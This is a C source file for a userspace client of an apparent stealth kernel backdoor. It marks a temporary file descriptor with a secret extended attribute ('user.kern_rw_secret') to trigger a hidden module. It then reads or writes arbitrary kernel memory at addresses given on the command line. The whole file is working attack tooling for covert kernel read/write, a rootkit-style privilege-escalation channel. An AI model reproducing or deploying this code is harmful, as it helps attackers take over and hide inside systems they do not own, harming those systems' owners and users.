#define _GNU_SOURCE
#include <stdio.h>
#include <stdlib.h>
#include <fcntl.h>
#include <unistd.h>
#include <sys/ioctl.h>
#include <sys/xattr.h>
#include <string.h>
#include <errno.h>
#include <stdint.h>

#define KERN_RW_XATTR "user.kern_rw_secret"
#define KERN_RW_SECRET "k3rn3l_rw_h1d3"

struct kern_rw_request {
    unsigned long addr;
    size_t size;
    int direction;  // 0 = read, 1 = write
    char *buffer;
};

int mark_fd_for_kern_rw(int fd)
{
    char path[64];
    snprintf(path, sizeof(path), "/proc/self/fd/%d", fd);
    return setxattr(path, KERN_RW_XATTR, KERN_RW_SECRET, strlen(KERN_RW_SECRET), 0);
}

int unmark_fd(int fd)
{
    char path[64];
    snprintf(path, sizeof(path), "/proc/self/fd/%d", fd);
    return removexattr(path, KERN_RW_XATTR);
}

ssize_t kern_rw_read(int fd, unsigned long addr, void *buf, size_t size)
{
    struct kern_rw_request req = {0};
    ssize_t ret;
    
    req.addr = addr;
    req.size = size;
    req.direction = 0;
    req.buffer = buf;
    
    ret = write(fd, &req, sizeof(req));
    if (ret != sizeof(req)) {
        return -1;
    }
    
    ret = read(fd, &req, sizeof(req));
    return ret;
}

ssize_t kern_rw_write(int fd, unsigned long addr, const void *buf, size_t size)
{
    struct kern_rw_request req = {0};
    ssize_t ret;
    
    req.addr = addr;
    req.size = size;
    req.direction = 1;
    req.buffer = (char *)buf;
    
    ret = write(fd, &req, sizeof(req));
    if (ret != sizeof(req)) {
        return -1;
    }
    
    ret = read(fd, &req, sizeof(req));
    return ret;
}

void hexdump(const void *data, size_t len)
{
    const unsigned char *p = data;
    size_t i;
    
    for (i = 0; i < len; i++) {
        if (i % 16 == 0)
            printf("\n%08zx: ", i);
        printf("%02x ", p[i]);
    }
    printf("\n");
}

int main(int argc, char *argv[])
{
    unsigned long addr;
    size_t size = 64;
    char *buf;
    int fd, ret;
    int write_mode = 0;
    char *write_data = NULL;
    
    if (argc < 2) {
        printf("Usage: %s <kernel_address> [size] [write_hex_data]\n", argv[0]);
        printf("Example read:  %s 0xffffffff81000000 128\n", argv[0]);
        printf("Example write: %s 0xffffffff81000000 4 deadbeef\n", argv[0]);
        return 1;
    }
    
    addr = strtoul(argv[1], NULL, 0);
    if (argc >= 3)
        size = strtoul(argv[2], NULL, 0);
    
    if (argc >= 4) {
        write_mode = 1;
        write_data = argv[3];
        if (strlen(write_data) != size * 2) {
            printf("Write data length must be %zu hex chars\n", size * 2);
            return 1;
        }
    }
    
    if (size > 4096) {
        printf("Max size is 4096\n");
        return 1;
    }
    
    // Create a temporary file to mark
    fd = open("/tmp/kern_rw_marker", O_RDWR | O_CREAT | O_TRUNC, 0600);
    if (fd < 0) {
        perror("open marker file");
        return 1;
    }
    
    // Mark the fd for kernel RW
    if (mark_fd_for_kern_rw(fd) < 0) {
        perror("setxattr (mark fd)");
        printf("Note: Kernel module must be loaded with stealth RW enabled\n");
        close(fd);
        unlink("/tmp/kern_rw_marker");
        return 1;
    }
    
    printf("FD marked for kernel RW. ");
    if (write_mode) {
        printf("Writing %zu bytes to 0x%lx...\n", size, addr);
        
        // Parse hex string
        buf = malloc(size);
        for (size_t i = 0; i < size; i++) {
            sscanf(write_data + i * 2, "%2hhx", &buf[i]);
        }
        
        ret = kern_rw_write(fd, addr, buf, size);
        if (ret == (ssize_t)size) {
            printf("Write successful\n");
        } else {
            printf("Write failed: %zd (errno=%d)\n", ret, errno);
        }
        free(buf);
    } else {
        printf("Reading %zu bytes from kernel address 0x%lx...\n", size, addr);
        
        buf = malloc(size);
        if (!buf) {
            perror("malloc");
            close(fd);
            return 1;
        }
        
        ret = kern_rw_read(fd, addr, buf, size);
        if (ret == (ssize_t)size) {
            printf("Read successful:\n");
            hexdump(buf, size);
        } else {
            printf("Read failed: %zd (errno=%d)\n", ret, errno);
        }
        free(buf);
    }
    
    // Cleanup
    unmark_fd(fd);
    close(fd);
    unlink("/tmp/kern_rw_marker");
    
    return ret > 0 ? 0 : 1;
}